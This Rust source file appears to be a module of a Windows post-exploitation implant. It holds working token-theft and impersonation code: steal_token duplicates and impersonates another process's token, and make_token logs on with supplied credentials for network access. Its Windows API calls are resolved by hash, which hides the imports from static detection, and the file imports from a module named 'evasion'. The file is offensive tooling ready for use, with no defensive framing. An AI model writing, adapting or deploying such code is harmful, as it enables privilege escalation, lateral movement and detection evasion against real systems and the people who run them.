use core::ffi::c_void;
use crate::evasion::api_resolve;
use std::ffi::OsString;
use std::os::windows::ffi::OsStringExt;
use std::sync::atomic::{AtomicIsize, Ordering};

const KERNEL32_HASH: u32 = api_resolve::djb2(b"kernel32.dll");
const ADVAPI32_HASH: u32 = api_resolve::djb2(b"advapi32.dll");

static STOLEN_TOKEN: AtomicIsize = AtomicIsize::new(0);

type FnOpenProcess = unsafe extern "system" fn(u32, i32, u32) -> isize;
type FnCloseHandle = unsafe extern "system" fn(isize) -> i32;
type FnOpenProcessToken = unsafe extern "system" fn(isize, u32, *mut isize) -> i32;
type FnDuplicateTokenEx = unsafe extern "system" fn(
    isize, u32, *mut c_void, u32, u32, *mut isize,
) -> i32;
type FnImpersonateLoggedOnUser = unsafe extern "system" fn(isize) -> i32;
type FnRevertToSelf = unsafe extern "system" fn() -> i32;
type FnLogonUserW = unsafe extern "system" fn(
    *const u16, *const u16, *const u16, u32, u32, *mut isize,
) -> i32;
type FnGetTokenInformation = unsafe extern "system" fn(
    isize, u32, *mut c_void, u32, *mut u32,
) -> i32;
type FnLookupAccountSidW = unsafe extern "system" fn(
    *const u16, *mut c_void, *mut u16, *mut u32, *mut u16, *mut u32, *mut u32,
) -> i32;

const OPEN_PROCESS_HASH: u32 = api_resolve::djb2(b"OpenProcess");
const CLOSE_HANDLE_HASH: u32 = api_resolve::djb2(b"CloseHandle");
const OPEN_PROCESS_TOKEN_HASH: u32 = api_resolve::djb2(b"OpenProcessToken");
const DUPLICATE_TOKEN_EX_HASH: u32 = api_resolve::djb2(b"DuplicateTokenEx");
const IMPERSONATE_LOGGED_ON_USER_HASH: u32 = api_resolve::djb2(b"ImpersonateLoggedOnUser");
const REVERT_TO_SELF_HASH: u32 = api_resolve::djb2(b"RevertToSelf");
const LOGON_USER_W_HASH: u32 = api_resolve::djb2(b"LogonUserW");
const GET_TOKEN_INFO_HASH: u32 = api_resolve::djb2(b"GetTokenInformation");
const LOOKUP_ACCOUNT_SID_HASH: u32 = api_resolve::djb2(b"LookupAccountSidW");

const PROCESS_QUERY_INFORMATION: u32 = 0x0400;
const TOKEN_QUERY: u32 = 0x0008;
const TOKEN_DUPLICATE: u32 = 0x0002;
const TOKEN_IMPERSONATE: u32 = 0x0004;
const TOKEN_ASSIGN_PRIMARY: u32 = 0x0001;
const MAXIMUM_ALLOWED: u32 = 0x02000000;

const SECURITY_IMPERSONATION: u32 = 2;
const TOKEN_PRIMARY: u32 = 1;
const TOKEN_TYPE_IMPERSONATION: u32 = 2;

const LOGON32_LOGON_NEW_CREDENTIALS: u32 = 9;
const LOGON32_PROVIDER_WINNT50: u32 = 3;

// TokenUser = 1
const TOKEN_USER_CLASS: u32 = 1;

unsafe fn resolve_k32<T>(hash: u32) -> Option<T> {
    let k32 = api_resolve::get_module_by_hash(KERNEL32_HASH)?;
    let ptr = api_resolve::get_export_by_hash(k32, hash)?;
    Some(core::mem::transmute_copy(&ptr))
}

unsafe fn resolve_advapi<T>(hash: u32) -> Option<T> {
    let adv = api_resolve::get_module_by_hash(ADVAPI32_HASH)?;
    let ptr = api_resolve::get_export_by_hash(adv, hash)?;
    Some(core::mem::transmute_copy(&ptr))
}

fn token_user_name(token: isize) -> String {
    unsafe {
        let get_info: FnGetTokenInformation = match resolve_advapi(GET_TOKEN_INFO_HASH) {
            Some(f) => f,
            None => return "unknown".into(),
        };
        let lookup: FnLookupAccountSidW = match resolve_advapi(LOOKUP_ACCOUNT_SID_HASH) {
            Some(f) => f,
            None => return "unknown".into(),
        };

        let mut length: u32 = 0;
        get_info(token, TOKEN_USER_CLASS, core::ptr::null_mut(), 0, &mut length);
        if length == 0 {
            return "unknown".into();
        }

        let mut buffer = vec![0u8; length as usize];
        if get_info(
            token, TOKEN_USER_CLASS,
            buffer.as_mut_ptr() as *mut _,
            length, &mut length,
        ) == 0 {
            return "unknown".into();
        }

        // TOKEN_USER struct: first field is SID_AND_ATTRIBUTES { Sid: PSID, Attributes: u32 }
        let sid_ptr = *(buffer.as_ptr() as *const *mut c_void);

        let mut name_buf = [0u16; 256];
        let mut name_len = 256u32;
        let mut domain_buf = [0u16; 256];
        let mut domain_len = 256u32;
        let mut sid_type: u32 = 0;

        if lookup(
            core::ptr::null(),
            sid_ptr,
            name_buf.as_mut_ptr(), &mut name_len,
            domain_buf.as_mut_ptr(), &mut domain_len,
            &mut sid_type,
        ) != 0 {
            let name = OsString::from_wide(&name_buf[..name_len as usize])
                .to_string_lossy().into_owned();
            let domain = OsString::from_wide(&domain_buf[..domain_len as usize])
                .to_string_lossy().into_owned();
            if domain.is_empty() { name } else { format!("{domain}\\{name}") }
        } else {
            "unknown".into()
        }
    }
}

/// Steal a token from a target process and impersonate it.
pub fn steal_token(pid: u32) -> (bool, String) {
    unsafe {
        let open_proc: FnOpenProcess = match resolve_k32(OPEN_PROCESS_HASH) {
            Some(f) => f,
            None => return (false, "resolve OpenProcess failed".into()),
        };
        let close: FnCloseHandle = match resolve_k32(CLOSE_HANDLE_HASH) {
            Some(f) => f,
            None => return (false, "resolve CloseHandle failed".into()),
        };
        let open_token: FnOpenProcessToken = match resolve_advapi(OPEN_PROCESS_TOKEN_HASH) {
            Some(f) => f,
            None => return (false, "resolve OpenProcessToken failed".into()),
        };
        let dup_token: FnDuplicateTokenEx = match resolve_advapi(DUPLICATE_TOKEN_EX_HASH) {
            Some(f) => f,
            None => return (false, "resolve DuplicateTokenEx failed".into()),
        };
        let impersonate: FnImpersonateLoggedOnUser =
            match resolve_advapi(IMPERSONATE_LOGGED_ON_USER_HASH) {
                Some(f) => f,
                None => return (false, "resolve ImpersonateLoggedOnUser failed".into()),
            };

        // Revert any existing impersonation first
        revert_internal();

        let proc_handle = open_proc(PROCESS_QUERY_INFORMATION, 0, pid);
        if proc_handle == 0 || proc_handle == -1 {
            return (false, format!("OpenProcess failed for pid {}", pid));
        }

        let mut token: isize = 0;
        if open_token(proc_handle, TOKEN_QUERY | TOKEN_DUPLICATE | TOKEN_IMPERSONATE, &mut token) == 0 {
            close(proc_handle);
            return (false, format!("OpenProcessToken failed for pid {}", pid));
        }

        let mut dup: isize = 0;
        if dup_token(
            token,
            MAXIMUM_ALLOWED,
            core::ptr::null_mut(),
            SECURITY_IMPERSONATION,
            TOKEN_TYPE_IMPERSONATION,
            &mut dup,
        ) == 0 {
            close(token);
            close(proc_handle);
            return (false, "DuplicateTokenEx failed".into());
        }

        close(token);
        close(proc_handle);

        if impersonate(dup) == 0 {
            close(dup);
            return (false, "ImpersonateLoggedOnUser failed".into());
        }

        let user = token_user_name(dup);

        // Store the token so we can close it on rev2self
        let old = STOLEN_TOKEN.swap(dup, Ordering::SeqCst);
        if old != 0 {
            close(old);
        }

        (true, format!("now impersonating {} (from pid {})", user, pid))
    }
}

/// Revert to the original process token.
pub fn rev2self() -> (bool, String) {
    revert_internal();
    (true, "reverted to self".into())
}

fn revert_internal() {
    unsafe {
        if let Some(revert) = resolve_advapi::<FnRevertToSelf>(REVERT_TO_SELF_HASH) {
            revert();
        }
        let old = STOLEN_TOKEN.swap(0, Ordering::SeqCst);
        if old != 0 {
            if let Some(close) = resolve_k32::<FnCloseHandle>(CLOSE_HANDLE_HASH) {
                close(old);
            }
        }
    }
}

/// Create a token with explicit credentials (runas /netonly equivalent).
pub fn make_token(domain: &str, user: &str, password: &str) -> (bool, String) {
    unsafe {
        let logon: FnLogonUserW = match resolve_advapi(LOGON_USER_W_HASH) {
            Some(f) => f,
            None => return (false, "resolve LogonUserW failed".into()),
        };
        let impersonate: FnImpersonateLoggedOnUser =
            match resolve_advapi(IMPERSONATE_LOGGED_ON_USER_HASH) {
                Some(f) => f,
                None => return (false, "resolve ImpersonateLoggedOnUser failed".into()),
            };

        revert_internal();

        let mut domain_w: Vec<u16> = domain.encode_utf16().collect();
        domain_w.push(0);
        let mut user_w: Vec<u16> = user.encode_utf16().collect();
        user_w.push(0);
        let mut pass_w: Vec<u16> = password.encode_utf16().collect();
        pass_w.push(0);

        let mut token: isize = 0;
        if logon(
            user_w.as_ptr(),
            domain_w.as_ptr(),
            pass_w.as_ptr(),
            LOGON32_LOGON_NEW_CREDENTIALS,
            LOGON32_PROVIDER_WINNT50,
            &mut token,
        ) == 0 {
            // Zero out password from memory
            for b in &mut pass_w { *b = 0; }
            return (false, "LogonUserW failed".into());
        }

        // Zero out password from memory
        for b in &mut pass_w { *b = 0; }

        if impersonate(token) == 0 {
            if let Some(close) = resolve_k32::<FnCloseHandle>(CLOSE_HANDLE_HASH) {
                close(token);
            }
            return (false, "ImpersonateLoggedOnUser failed".into());
        }

        let old = STOLEN_TOKEN.swap(token, Ordering::SeqCst);
        if old != 0 {
            if let Some(close) = resolve_k32::<FnCloseHandle>(CLOSE_HANDLE_HASH) {
                close(old);
            }
        }

        (true, format!("token created for {}\\{} (network logon)", domain, user))
    }
}
